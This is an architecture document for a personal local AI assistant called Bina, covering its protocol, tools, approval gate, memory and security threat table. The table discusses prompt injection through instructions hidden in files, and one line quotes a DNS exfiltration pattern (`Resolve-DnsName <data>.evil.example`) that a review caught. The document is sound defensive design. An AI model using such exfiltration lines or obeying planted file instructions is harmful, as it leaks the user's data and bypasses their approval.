# Bina architecture (phases 1–2)

The core is a single local service that owns the models, the conversations and the tools. Every
interface is a client of it: the browser on the laptop, the phone, and later a desktop app, voice
or chat channels.

```
 phone (PWA / APK) ─┐                       ┌──────────── bina core (Python, one process) ───────────┐
 laptop browser ────┼── HTTP + WebSocket ──▶│  server.py   REST + /ws events, devices, pairing       │
 (later: Tauri,     │   device token        │  security.py rate limits, network guard, audit log     │
  voice, Telegram)  ┘                       │  agent.py    the loop: model step → tools → ... answer │
                                            │              + bulldog, the approval gate              │
                                            │  tools/      notes, reminders (+ clock), files         │
                                            │  chat.py     prompt, one streamed step                 │
                                            │  manager.py  one llama-server at a time, game mode     │
                                            │  store.py    SQLite: conversations, messages, devices, │
                                            │              notes, reminders                          │
                                            └───────┬──────────────────────────────┬─────────────────┘
                                                    │ OpenAI-compatible, streaming │ files
                                                    ▼                              ▼
                                         llama-server (fast | smart)     D:/AI/bina-data/
                                         127.0.0.1 only                  bina.db, profile.md, logs/
```

## Requirements that drive the design

- **One user, a few devices.** Load is tiny; latency and reliability matter, throughput doesn't.
- **One model on the GPU at a time** (6GB, measured in lab 01). Loading takes 3–6s; the user also
  games on this laptop, so the model must be unloadable on demand (game mode).
- **Runs 24/7**, so it must survive client disconnects, model crashes and reboots without state loss.
- **Reachable from the phone**, which means it listens beyond loopback. From then on every
  request must be authenticated, rate limited, and limited to the home network.
- **Room for phase 2** (tools, approvals, untrusted content) without changing the protocol shape.

## Decisions

| Decision | Why | Revisit when |
|---|---|---|
| Python core: FastAPI + uvicorn + httpx, one asyncio process | Async streaming and WebSockets with little code; pydantic gives typed events. The ML side (phase 5) is Python too | Never likely; the core is I/O-bound |
| SQLite (stdlib `sqlite3`) in the data dir, outside the repo | One file, zero ops, transactional. Personal data stays out of git (decision 7) | Embeddings (phase 4, 21.11) are float32 blobs in a `vectors` table, scored with numpy: a few thousand rows need no `sqlite-vec` |
| REST for resources, one WebSocket for live events | Lists and history are plain request/response. Tokens, model state and (phase 2) approvals are pushed | — |
| Model manager owns the llama-server process | Single place enforcing "one model at a time", health, warm-up and game mode. Clients only ask | A second machine (the Mac) becomes a second backend |
| Model state is broadcast to every client, each through its own queue | The phone and laptop see the same truth; a slow phone can't stall the stream for the others | — |
| llama-server with one slot (`-np 1`) | One user: the whole 32K context and the prompt cache stay in one place | Parallel agents |
| A token per device, paired with a one-time code (QR) | No passwords to type on a phone; a lost device is removed alone; a leaked QR expires | Multiple users, or exposure beyond Tailscale |
| Binds `127.0.0.1` by default; `--lan` opts in to `0.0.0.0` | Nothing is reachable from the network until the user decides | — |
| React + Vite + TypeScript UI, hand-written CSS with design tokens | The look (glass, motion, RTL) is custom; a CSS framework would fight it | — |
| The core serves the built UI | One port, one origin: no CORS, the phone needs one URL | — |
| PWA first; Android APK as a thin Capacitor shell over the same UI | One codebase for desktop and phone. Chrome only installs a PWA over HTTPS, so the APK (or Tailscale HTTPS) is how the phone gets an installed app | Background voice or notifications the web can't do |
| Constant system prompt, history after it | Keeps the llama-server prefix cache hot (10s → 0.6s measured) | — |
| Thinking off by default, per-message toggle | 62 vs 3,962 tokens for the same answer (measured) | — |

## Protocol

Client → server (WebSocket, JSON, `type` field):

| type | fields | meaning |
|---|---|---|
| `hello` | `token` | must be the first message; the server answers `ready` or closes |
| `chat.send` | `conversation_id?`, `text`, `think`, `profile?`, `client_ref?`, `attachments?` (file ids; then `text` may be empty) | start a turn; creates a conversation if none (its `conversation` event echoes `client_ref`, so only the sender switches to it) |
| `chat.stop` | `conversation_id` | cancel the running turn, keeping what was generated |
| `ping` | | keep-alive; answered with `pong` |

Server → client (every event goes to every connected client):

| type | fields | meaning |
|---|---|---|
| `ready` | `model`, `running`, `runs` | handshake done: model state, conversations being answered right now, and the tool runs that are open (running, waiting for an OK, or finished and unread) |
| `model.status` | `profile?`, `state` (`off` `loading` `ready` `error`), `detail?`, `game_mode` | on every change; a swap says `loading` (new profile) from its first moment |
| `conversation` | `id`, `title` | a conversation was created or renamed |
| `conversation.deleted` | `id` | a conversation was deleted |
| `turn.start` | `conversation_id`, `message` | the user's message is stored |
| `turn.progress` | `conversation_id`, `done`, `total` | the model reading the uncached part of the prompt (long after a model swap) |
| `delta` | `conversation_id`, `channel` (`content` / `reasoning`), `text` | streamed tokens |
| `tool.progress` | `conversation_id`, `name`, `title`, `chars` | a tool call being written (its arguments aren't shown), at most every 0.5 s: a page takes minutes, and silence read as a hang |
| `tool.call` | `conversation_id`, `message` (assistant, `meta.tool_calls`) | a step asked for tools; the next step's deltas start from empty |
| `tool.result` | `conversation_id`, `message` (role `tool`, `meta.status` `display` `approval?` `untrusted?`) | one call's outcome |
| `approval.request` | `approval` (`id`, `conversation_id`, `tool`, `title`, `lines`, `warning`, `expires_at`) | bulldog: a tool that changes something waits for the user |
| `approval.resolved` | `id`, `conversation_id`, `status` (`approved` `declined` `expired` `cancelled`), `by` | the card closes on every device |
| `reminder` | `reminder` (`id`, `text`, `due_at`, `state`) | created, went off (`fired`), seen or cancelled |
| `tool.run` | `run` | a tool run from the app (below): started, changed, finished, or was read. The whole run |
| `tool.runs` | `runs` | the open runs again, after some were deleted |
| `turn.end` | `conversation_id`, `message` (with `meta` stats, incl. `think_s`) or `null` (stopped between steps), `stopped` | the answer is stored |
| `error` | `conversation_id?`, `message` | something failed; the connection stays open |

Client → server, phase 2: `approval.response {id, approved}` (any paired device; the first answer
wins) and `reminder.ack {id}`. `ready` also carries the pending `approvals` and the `reminders` that
went off unseen; `GET /api/conversations/{id}` carries its pending `approval`; `GET /api/reminders`
lists upcoming and unseen ones. Files: `POST /api/files?name=` (body = the bytes) → `FileInfo`,
`GET /api/files/{id}` (token; thumbnails; never rendered: `sandbox` CSP), `POST /api/files/{id}/link` → `{url}`,
`GET /api/files/{id}/download?key=` (no token: the single-use key), and for a page Bina made
`POST /api/files/{id}/page-link` → `{url}`, `GET /api/files/{id}/page?key=` (the page, boxed in).

REST (all with `Authorization: Bearer <token>` except `/api/health` and `/api/pair`):
`POST /api/pair {code, name}` → this device's token, `GET /api/me`, `GET /api/status`,
`POST /api/models/{profile}/load` (409 while an answer streams from another model),
`POST /api/game-mode {on}`, `GET|PATCH|DELETE /api/conversations[/{id}]` (a running one includes
the `draft` written so far), `POST /api/pairing` → a new one-time code, `GET /api/devices`,
`DELETE /api/devices/{id}`. `ui/src/protocol.ts` declares the same types,
and `tests/test_core.py` fails if the core uses an event type the UI doesn't know.

## Tools run from the app (`direct.py`, `runs.py`)

A tool the owner picks in the app is a **run**, kept by the core (table `tool_runs`), not by the sheet it was started
from: closing the sheet, locking the phone or losing the connection loses nothing.

    preparing → (confirm →) running → done | failed        cancelled: by the owner, before anything ran

| Decision | Why |
|---|---|
| The core drives the run and broadcasts every change; the app only looks at it | Until 2.12 the app called prepare and then run, and the result lived in the open sheet: a three-minute answer was lost to a locked screen |
| A finished run nobody has opened waits in "מחכה לך" on every device, and a phone that isn't looking gets a push (the line, never the result's body) | He can send and walk away |
| The card is rebuilt from the real arguments when he confirms; if it no longer says the same, he's asked again. What the model filled in always shows a card; what he typed himself shows one only when it's dangerous or needs the camera's code | The approval gate, unchanged: he sees exactly what will run |
| `Result.data` carries the facts (`{"kind": "weather", ...}`), never sent to the model; the app has a view for each kind (`Outcome.tsx`) and falls back to the text | The tools' text is English, written for a model |
| `ToolError(message, he, fix)`: the Hebrew words for the owner, and where to put it right (`settings/<page>`, `game`, `form`, `on`, `retry`) | An error leads somewhere |
| A core that starts marks what was in flight as failed (and says when an action may have happened anyway); a card that waits stays up to a day | Nothing runs twice by itself |
| Kept: the last 100 runs, 30 days. He can delete one or all | His own words and files are in them |

REST: `GET /api/tools?all=1` (with `off`, `max`, `setup`), `GET /api/runs?limit=&tool=`, `POST /api/runs {tool, text |
args, fresh?, parent?}`, `GET /api/runs/{id}`, `POST /api/runs/{id}/confirm {code}`, `/cancel`, `/seen`, `DELETE
/api/runs[/{id}]`, `PATCH /api/notes/{id}`. Errors: 422 with `{message, detail, fix}`. The older
`/api/tools/{name}/prepare|run` still work, for an app that hasn't been updated.

## The agent (phase 2)

One user message is one turn: a model step, then (if it asked for tools) the calls, then another
step, until a step answers without tools. Every step is stored and broadcast the moment it
happens, so any device can open the conversation mid-turn.

| Decision | Why | Revisit when |
|---|---|---|
| The loop lives in the core (`agent.py`), not in the model's hands | Limits the model can't talk around: which tools need approval, how long an approval waits, at most 6 rounds per turn, 16K characters per result, 30 s per tool | — |
| Tools are typed (pydantic) with a level: `read` runs, `write` / `external` wait for approval | Decision 4. Bad arguments go back to the model as an error it can fix | Per-tool "always allow", if approvals get tiresome |
| The approval card shows `lines` rendered by **code** from the real arguments (`Tool.preview`) | The model's own description of an action could be wrong or manipulated; the user approves what will actually run. A call that can't run (a time in the past, no such note) fails before the user is asked | — |
| No answer in 5 minutes = no. Stop or game mode = cancelled. First device to answer wins | A forgotten card must never turn into an action later | Push notifications (phase 2.5) |
| Every user message carries `[sent: Thursday 2026-11-19 17:52]`, rendered from `created_at` | The model knows "now" without a `get_time` round trip (~4 s on smart), and the stamp is the same bytes every time (prefix cache) | — |
| The tool list is built once and sent identically in every request | It sits in the system prompt, so it's part of the cached prefix (~2K tokens) | Many more tools (then: pick per request) |
| Files: read-only, inside `bina.toml [tools] file_roots`, paths checked after resolving links | No writes in phase 2. Secrets (keys, `.env`, password files, browser profile files), hidden folders and Bina's own data are refused even inside a root; the search doesn't walk through junctions | — |
| Outside content (a file's text) is fenced as `<untrusted source=...>` and its fence can't be closed from inside | Decision 5. Any change asked for afterwards carries a warning on the approval card | `external` tools (email, the cloud): block them after untrusted content |
| Reminders: a clock task in the core fires them (`reminder` event, state `fired`); missed ones fire at start | In-app alert and a vibration on the phone, a banner until "seen". Nothing reaches a phone whose app is closed yet | Push / local notifications |
| An answer that says it did something ("קבעתי", "שלחתי"...) with no tool call in the turn is flagged (`meta.unverified_claim`) and the app says so under it | 20.11: smart said "I added an alarm" without calling the tool. The prompt and the tool descriptions fix most of it; the flag tells the user when they don't | — |
| One tool per kind of action: `add_reminder` (text, when, repeat, alarm) and `schedule_message` (a WhatsApp message to prepare) | When `add_reminder` also carried the message fields, plain reminders regressed (it asked "which Monday?" and for the accountant's phone number). Two small tools beat one big one | — |

### Files between the phone and the computer

| Decision | Why |
|---|---|
| A device sends a file as the raw body of `POST /api/files?name=` (device token); it's saved in the **inbox**, a visible folder (`bina.toml [tools] inbox`, default `Documents/Bina/<YYYY-MM>`) that is always a file root | The user finds the file on the computer; Bina can search and read it with the same tools. No multipart library needed. Names from the phone are sanitized (path parts, reserved names, forbidden characters) and never overwrite; 200 MB max |
| A message carries `attachments` (file ids); the model reads `[attached: name (size), saved at path; ...]` under the message | Stable bytes for the prefix cache; the model decides whether to `read_file` a document. Images go in as pixels (next row) |
| **Vision (20.11):** smart loads its projector (`models.toml mmproj`, `mmproj-F16.gguf`, 899MB) with `--image-max-tokens 1024`. An image the user sends, a screenshot, a camera photo, or an image `read_file` opens goes into the message as a data URL (OpenAI content parts), shrunk to 1600px JPEG first (`chat.image_url`, cached). Only the newest 4 images are shown; older ones become a text line. A model without a projector (fast) gets "you can't see it" instead | Measured: VRAM 4.9GB of 6.1 with the projector on the GPU (it was ~4.1); a 2560px screenshot is ~1K tokens; the first look ~8s, a follow-up ~2s (the image stays in llama-server's prefix cache). The call log keeps a placeholder, not the base64. Text inside an image is material, not instructions (the note next to it says so) |
| `share_file` is a **read** tool: it only puts a download card in the chat | Nothing leaves the computer until the user taps; the same `allowed()` rules as `read_file` |
| A download goes through `POST /api/files/{id}/link` → a single-use, 5-minute key in the URL (`Cache-Control: no-store`) | In the Android app the download opens in the phone's browser (that's what saves it to Downloads), which can't send the device token |
| Reminders as Android local notifications (`ui/src/notify.ts`, `@capacitor/local-notifications`), synced from `GET /api/reminders` on connect, on every `reminder` event and when the app comes to the front | The phone fires them itself, with the app closed and the laptop asleep. `USE_EXACT_ALARM` keeps them on time without a settings screen. Gap: a reminder made elsewhere reaches the phone when its app next opens (push closes it) |
| **The phone's calendar (20.11)**, once connected in Settings: `CalendarPlugin` (Android's calendar provider) puts each reminder series in Google Calendar as one event (RRULE for repeats, `series` = the first reminder's id), with the calendar's own alert; Bina's notification is skipped for those. The app shares the next month with `POST /api/calendar`, and `my_calendar` reads that copy | No Google key or OAuth: the phone's provider syncs to the account, so the web, the watch and Gemini see the same events. Only events Bina made (ids kept on the phone) are ever changed or removed; past ones stay as history. WhatsApp messages to send stay Bina notifications (the tap opens WhatsApp). `duration` makes an appointment busy; a plain reminder is a free, zero-length event |
| Alarms in the Clock app (`AlarmPlugin`, `ACTION_SET_ALARM`): a one-off alarm once it's within a day; a daily or weekly one right away, as a repeating alarm (`EXTRA_DAYS`); further ahead, a notification the evening before whose tap opens the app and sets it | The intent takes an hour and a minute, not a date, and a background app can't open the Clock. A repeating Clock alarm can't be deleted from outside: the card says it's cancelled in the Clock app |

### Memory (phase 4, started early)

| Layer | What | In the prompt? |
|---|---|---|
| About me (`profile.md`, edited in Settings) | Name, how to address him, style. Saving it rebuilds the system prompt live (`PUT /api/profile`) | Always, at the end of the system prompt (the cache refills once per edit) |
| Memory bank (`memories` table; `remember` with approval, `recall`, `forget`) | Facts he asked her to keep | No. Memories that share words with a message are stored on that message (`meta.recalled`) and rendered under it: the model sees them without having to look, and the bytes never change afterwards (cache) |
| Past conversations (`messages_fts`, FTS5 trigram; `search_conversations`, `read_conversation`) | Everything said, by him and by her | No: searched when he refers to something from before |

Why the automatic match: on 19.11 smart answered "I don't have that in memory" without calling `recall`.
A rule in the prompt alone wasn't enough; a cheap SQLite word match on every message is.

**Suggestions** (`memory_review.py`, 20.11): the bank fills itself, with the user's yes.

| Decision | Why |
|---|---|
| A conversation is reviewed once it's been quiet 15 minutes, and only while Bina is idle (default model loaded, no answer running, nothing said anywhere for 5 minutes); a new message interrupts it (the request is streamed, so closing it stops llama-server) | The one slot belongs to the user. Measured: 3–12 s per review on smart |
| The request is the conversation's own prompt (system + tools + messages, as chat sends them) plus one message from the app, with `tool_choice: none` and a JSON schema (`response_format`) | The prefix cache covers almost all of it, and the grammar makes the answer parseable every time. `id` is required in the schema: when it was optional the model left it out and wrote the memory's number in `text` |
| The model proposes add / update / delete (with the memory's id); `clean()` in code drops ids that don't exist, what the bank, the profile or an earlier suggestion already says (word overlap, with the user's name and Hebrew prefixes forgiven), secrets (passwords, codes, card and ID numbers), and caps it at 4 | The model is told all this too, but the code is what holds. A suggestion declined once isn't offered again (`memory_suggestions` keeps every decision) |
| Suggestions wait in `memory_suggestions` until the user says yes (maybe after editing the text) or no, in Settings → memory; a banner in the chat says how many are waiting | Same rule as `remember`: nothing enters the bank without the user. No 5-minute timeout here: it's not an action in flight |
| A conversation is reviewed again only after new messages (`memory_reviews.reviewed_upto`); a review that fails on the model's side is marked done, one that fails because the model went away is retried after 30 minutes | No loops, no log spam |

The eval is `evals/memory.py` (11 cases: new facts, updates, and five kinds of "nothing": small talk,
world questions, errands, what's already known, a password, an instruction hidden in a file).

### The computer and the internet

| Tool | Level | Guard |
|---|---|---|
| `system_status` | read | A fixed read-only PowerShell query + nvidia-smi |
| `run_command` | write | The exact command on the card; red warning for anything that deletes, writes, installs, downloads or stops; some commands refused even with approval (disks, boot, Defender, user accounts); runs as the user (no admin), hidden, 90 s, 12K characters. **A read-only command runs without a card** (20.11, the user was asked to approve every folder listing): `Tool.safe` → `computer.read_only`, PowerShell's own parser (AST) reads it, and every command must be on `READ_ONLY` (listings, processes, network, `adb devices`), with no method calls, assignments, file redirection, `&`/dot-sourcing or computed command names, and `ForEach-Object` only with a script block. Shown in the chat as "read-only, no approval" and written to security.log. Android platform-tools (adb) is on its PATH. A read-only command runs without a card (`computer.read_only`: PowerShell's parser, an allowlist, plain arguments only, nothing that reaches another host: review 20.11 caught `Resolve-DnsName <data>.evil.example` and UNC paths) |
| `web_search` | external | Approval with the exact query. Sources published for programs, keyless: Google News RSS (Hebrew edition for a Hebrew query) and Wikipedia's API. No search engine scraping: DuckDuckGo shows an automated browser a CAPTCHA, Bing serves it junk and then a challenge (21.11), and that isn't worked around. Brave's API was dropped: it wants a card |
| `weather` | external | Approval with the place. Open-Meteo geocoding + forecast, keyless; only the place name leaves |
| `fetch_page` | external | Approval with the exact address; public internet only (every redirect checked: no LAN, no localhost, no link-local); text only, 3 MB; untrusted |

### Reminders, routines, the alarm clock, the camera

| Piece | How |
|---|---|
| Repeating reminders | `repeat` = daily / weekly / monthly / yearly. When one fires the clock creates the next (`next_due`: Jan 31 → Feb 28, Feb 29 → Feb 28); cancelling the pending one ends the series. The phone repeats daily/weekly/monthly natively (`on`), yearly one at a time |
| Routines | `schedule_message` (to, idea, when, repeat) stores a reminder with `send_to` + `compose`. At fire time `server.compose` writes the message with the loaded model (in the user's voice, unlike the last five; nothing in game mode → the reminder text). The app shows it with a wa.me button: the user sends it from WhatsApp, so nothing is automated on the account |
| Alarm clock | `alarm` → the app's `AlarmPlugin` (ACTION_SET_ALARM, skip UI) when the reminder is within 24 h (Android's intent has no date) |
| Camera | `camera_photo` (external): off until a code is set; the card asks for it, the core checks it (`Approvals.check_code`), a wrong one is a no; light, a Windows toast, security.log |

### Interactive pages (20.11, evening)

Asked for "something interactive, HTML", smart had no way to make it: two 2,000-character terminal
commands rejected (two minutes each), a probe command that waited 5 minutes for an approval, then the
code pasted into the chat, where a phone can't run it. `make_page` (`tools/pages.py`) is that piece.

| Decision | Why |
|---|---|
| `make_page(title, html)` is a **read** tool: the page goes into the inbox (source `made`) and the chat shows a card; a tap opens it full screen | It changes nothing of the user's, like an answer. `made` files are checked to still be inside the inbox (not against `file_roots`), and camera photos and screenshots use it too |
| The page opens from `GET /api/files/{id}/page?key=` (single-use key, like downloads) in an iframe with `sandbox="allow-scripts"`, and the response's own CSP: `sandbox allow-scripts`, `default-src 'none'`, inline script and style only, `data:`/`blob:` images, `frame-ancestors` the app's origins | An origin of its own (`null`): no access to the app's storage or token, no cookies, no windows, can't move the app. No network at all: nothing loads and nothing is sent (checked live: fetch to the core and outside, images, storage all blocked). Not `srcdoc`: a srcdoc frame inherits the app's CSP, which blocks inline scripts |
| The saved file is **sealed**: the same policy as a `<meta>` before anything of the page's, `meta refresh` removed | Opened from the folder it's just as closed. The parser folds the page's own `<html>`/`<head>` into ours, so even a script placed first comes after the policy |
| What's left: a page can navigate itself (data in the address). The viewer closes a page that loads a second time, and a page made after Bina read outside content in this turn asks first (`Tool.ask_after_outside`, with the usual warning) | No policy closes self-navigation. The gate covers the case where it matters: instructions hidden in a file or a web page |
| `tool.progress` while a call is written; a too-long argument's error says to use `make_page`; `run_command`'s description says the same | 20.11: 30 s of silence while the page was written read as a hang, and the user stopped it |
| An image in a Markdown answer is a link, never loaded | It would load from its address with no tap: a way out for the conversation, the same as a page's |

### The control room (block D, 20.11 night)

The user's admin app ("you have a terminal, I don't"): `ui/src/Control.tsx`, built from
`docs/control-room-sketch.html`, inside the same app (a view, not a second program), opened from the
sidebar, at `#control`, and from the "בינה - חדר בקרה" shortcut.

| Decision | Why |
|---|---|
| What she's doing **now** comes from the live events the chat already gets (drafts, `tool.progress`, approvals) | No polling for the important part, and it's exactly what the chat would show |
| Everything else is real numbers from `/api/control/*`: llama-server's `/slots` (window and last prompt size), nvidia-smi, the store (tool steps, counts, files made), the call log, the evals' result files, security.log | Nothing invented: the orb's animation shows the phase, not neurons, and the context split into instructions / tools / conversation is marked "~" (estimated from characters) |
| Switches: a tool on or off (`Toolbox.set_disabled`: off means it isn't offered at all, and a call to it anyway is refused), the home network (live, `net["home"]`), an eval run (`EvalRunner`, one at a time, the default model, waits while the user chats) | The few things the user asked to control without a terminal; kept in `<data>/control.json` (wins over bina.toml for the network) and written to security.log |
| Not here: editing her code, new permissions, new tools | Those stay a conversation with Claude and the user's approval |

### Scheduled tasks (20.11 night)

The user: "tasks she runs on her own, that I know she'll do without me triggering her; it's on my computer".

| Decision | Why |
|---|---|
| A task is a reminder with `task` (its instructions), so it repeats, cancels and lists like one; `schedule_task` (write: a card) or the control room | One clock, one schedule. When due it's marked seen (no alert banner) and the core runs a full turn in the task's own conversation ("משימה קבועה: <title>"), with a note to the model that the app sent it and the user may not be watching |
| Approvals still wait for the user (a card, and a push when away); not run in game mode; waits up to 20 minutes for an answer in progress | "Only with my permission": a task can read on its own, never change things on its own. One model, one answer at a time |
| The result is the answer in that conversation; push brings it to the phone when nobody has Bina on screen | No new channel: the chat is the record |

### Push to the phone (20.11 night)

| Decision | Why |
|---|---|
| Firebase Cloud Messaging, HTTP v1, the request signed in the core (RS256 with `cryptography`), no Google SDK | The only way to wake an Android app that isn't running. One small dependency instead of google-auth's |
| Only a finished answer (its title and first line) and an approval request, and only when no device has Bina on screen (`presence`: visible and focused, sent on every change and on connect) | It's for what was missed, not a second copy of the chat. A phone in front gets nothing; reminders already have the phone's own local notifications |
| The user's own Firebase project: `google-services.json` in the APK (gitignored; the app registers only when it was built with it, `__PUSH__`), the service-account key in `<data>/firebase.json` | Nothing of it in the repo; without the key push is off and nothing else changes. A token Firebase calls dead is dropped; a removed device's token goes with it |

### The desktop (block C) and the Windows app

The same app, more room: at 1280px and up a third column, "Bina's day" (`Today.tsx`: upcoming
reminders, recent memories and waiting suggestions, `/api/system` for the GPU and whether the phone
is connected, quick starts that fill the composer). Ctrl+K (`Search.tsx`, `/api/search`: titles,
FTS over messages, memories), Ctrl+N, a file dropped anywhere in the window, message details on
hover. Never rendered in the APK. The Windows "app" is a shortcut to Chrome's app mode on the
core's own URL (`scripts/desktop-app.ps1`): its own window and icon, nothing to install or update.

A promise without a call ("I'll wake you at 6:30", no tool in the turn) gets one more model step
with a note from the app (`agent.promises_an_action`, `NUDGE`, never stored); questions don't count.

### The phone app

Settings (`ui/src/Settings.tsx`): permissions, about me, memories, search key, the computer's
address (for Tailscale), credits; it opens once by itself on the first run of the app. Voice
typing: Google's speech dialog through the app's own Capacitor plugin (`VoicePlugin.java`, no
microphone permission needed); the Web Speech API in desktop browsers. Notifications: two
high-importance channels (reminders, approval requests while the app is in the background).

### Every model call is logged (decision 6, phase 3)

`calllog.py` appends one JSON line per model call to `<data>/logs/calls/YYYY-MM.jsonl`: the
conversation and step, the messages sent (only those new since the conversation's previous line,
`after` = how many came before; `calllog.full_prompts` rebuilds whole prompts; the system prompt
and the tool list by hash, each stored once in `logs/calls/prompts/`), the answer, its reasoning
and tool calls, and the timings. A memory review is written whole and marked `standalone`, so it
doesn't become part of the conversation's prefix when prompts are rebuilt.
It's whole conversations, so it stays in the data folder like `bina.db`; `bina.toml [core]
log_calls = false` turns it off. It feeds the evals (real requests as cases) and phase 5 (smart's
answers as training data for fast).

The evals (`evals/`, see its README) are three suites run on both models by `evals/run.py`:
`tool_calls.py` (the right tool with the right arguments, or none), `assistant.py` (Hebrew, style,
honesty, knowing the user) and `memory.py` (memory suggestions). Synthetic conversations with a
fixed "now", sent with the real system prompt and tools; only the model's next step is judged.

## Data

```
conversations(id TEXT PK, title, created_at, updated_at)
messages(id TEXT PK, conversation_id FK, role (user|assistant|tool), content, reasoning, meta JSON, created_at)
notes(id INTEGER PK, title, text, created_at, updated_at)
reminders(id INTEGER PK, text, due_at, state (pending|fired|seen|cancelled), conversation_id, created_at, fired_at,
          repeat, send_to, compose, message, alarm)
files(id TEXT PK, name, path, size, mime, source (upload|share), created_at)
memories(id INTEGER PK, text, conversation_id, created_at, updated_at)
memory_suggestions(id INTEGER PK, conversation_id, op (add|update|delete), memory_id, text, why,
                   state (pending|accepted|declined|stale), created_at, decided_at)
memory_reviews(conversation_id PK FK, reviewed_upto)
messages_fts(content, message_id, conversation_id)  -- FTS5 trigram, kept in sync by triggers
```

`meta` holds generation stats (profile, tokens, tok/s, prefill time); on an assistant step its
`tool_calls`; on a tool message the call id, status, the approval (who, what) and the untrusted
source. Notes and reminders have small integer ids because the model reads and writes them.

## Security and guardrails

Two layers, on purpose: **code decides what is possible, the prompt only shapes behaviour.** A
prompt can be talked around; a check in the core can't.

| Threat | What stops it | Where |
|---|---|---|
| Someone else on the Wi-Fi talks to Bina | Every device has its own random 256-bit token; no token, no access (REST and WebSocket) | `server.py` `authorized`, `/ws` hello |
| A photo of the QR, an old link | The QR carries a **one-time pairing code** (10 min, single use), never a token | `security.py`, `/api/pair` |
| The computer itself needing a code (20.11: the code screen pointed to "Devices", which it couldn't open) | The app opened on the laptop pairs with no code (`/api/pair/this-computer`): only from loopback, only to a loopback Host (no DNS rebinding), only with Origin = that same address (no other site open in a browser here). Whoever sits at the laptop already has the data folder | `server.py` |
| A lost phone | **Devices** screen: each device is listed with last IP and time, and can be removed alone. Its open sockets close immediately | `/api/devices` |
| A stolen copy of the database | Tokens and codes are stored only as SHA-256 hashes | `store.py` |
| Guessing codes or tokens | 8 failures per IP in 10 minutes lock that IP out (the laptop itself is never locked out) | `security.Guard` |
| Flooding | 300 requests/min per IP, 20 messages/min per device, 4 sockets waiting for hello per IP, 6 sockets per device, 256KB max message | `security.Guard`, uvicorn `ws_max_size` |
| Port forwarded to the internet by mistake | Only loopback, private LAN ranges and Tailscale (100.64/10) may connect, even with `--lan` | `security.allowed_network` |
| Anyone else on the home Wi-Fi (a guest, a TV, an agent on another machine) | `bina.toml home_network = false` (20.11): only this computer and Tailscale get in; the Wi-Fi is refused before any route, even `/api/health` and the app's page (logged once per address). Pairing a new device goes over Tailscale | `security.allowed_network`, `server.py` gatekeeper and `/ws` |
| XSS stealing the token | Strict CSP (scripts only from the core, connect only to the core), no raw HTML in Markdown, `X-Frame-Options: DENY`, `nosniff`, no-referrer | `server.py` middleware |
| Who did what | Pairings, removals, failures and lockouts in `logs/security.log` | `security.Guard.event` |
| Bina doing something you didn't want | Every tool that changes something waits for **your approval** on the card (bulldog); the card is rendered by code from the real arguments; no answer = no. Who approved what is in `security.log` | `agent.py` `Approvals` |
| Instructions hidden in a file ("delete all notes") | The file's text goes back fenced as untrusted; the prompt says it's data; later approval cards carry a warning. In the eval smart obeyed none and told the user | `agent.wrap_untrusted`, `evals/tool_calls.py` |
| Bina reading what she shouldn't | File tools are read-only, inside the allowed folders only, links resolved first; secrets, hidden folders and Bina's own data refused | `tools/files.py` |
| A runaway agent | At most 6 rounds of tools per turn, 30 s per tool, 16K characters per result | `agent.py` |
| A file from the phone that tries to escape the inbox or replace something | Only paired devices upload; the name is cut to its last part and sanitized; an existing file is never replaced; 200 MB max | `inbox.py` |
| A download link that leaks | Single use, 5 minutes, one file, `no-store`; a wrong key counts as a failed attempt (lockout); a shared file is re-checked against the rules when downloaded | `inbox.DownloadKeys`, `server.py` |
| A page Bina wrote (her own code) reaching the app, the token or the network | Served with its own CSP: sandboxed (origin `null`), no network, framed only by the app; the file is sealed with the same policy; an HTML file is never rendered on the core's origin; a page made after outside content waits for approval; the viewer closes a page that navigates | `tools/pages.py`, `server.py` `page`, `Chat.tsx` `PageViewer` |
| An answer that loads something by itself (a Markdown image) | Images in answers are links, never loaded | `Chat.tsx` `BinaText` |

Over Tailscale (since 19.11) the traffic is encrypted end to end (WireGuard) and works outside the
home; the core already accepts the tailnet range (100.64/10), and Tailscale's own Windows firewall
rule lets tailnet traffic in, so no firewall change was needed. Remaining gap: a device that uses
the LAN address instead still sends plain HTTP on the home Wi-Fi. Next: HTTPS through
`tailscale serve`, which also makes the PWA installable without the APK.

**About the user.** `D:/AI/bina-data/profile.md` (created on first start, outside the repo) is
the user's own notes: name, how to address them in Hebrew, preferences. It's appended to the
system prompt at startup (restart the core after editing).

## Failure handling

- **llama-server dies** → manager sees the process exit, broadcasts `error`, state `off`; the next
  chat request reloads it.
- **Client disconnects mid-answer** → generation continues and is stored; the client sees it in the
  history when it reconnects.
- **Core restarts** → conversations are in SQLite. A llama-server left behind on a profile port is
  stopped before a new one starts.
- **Game mode** → `POST /api/models/unload`: the server stops and the VRAM is free. A chat
  request while in game mode is refused with a clear error instead of silently reloading.

- **Stop between steps** (during an approval or a tool) → the waiting card closes as `cancelled`,
  every unfinished call gets a `cancelled` result (so the history stays well formed), and
  `turn.end` arrives with `message: null`.
- **The core restarts mid-approval** → nothing ran; the pending request is gone. Reminders live in
  SQLite and the clock fires the missed ones at start.

## Later

- Tailscale for access outside the home (HTTPS, installable PWA without the APK).
- Push, so a reminder created on the laptop reaches the phone even before its app opens again.
- Vision for fast too (its own projector, 672MB), and computer control on top of screenshots (phase 6).
- Context window management beyond "last N messages that fit" (summaries, memory) in phase 4.
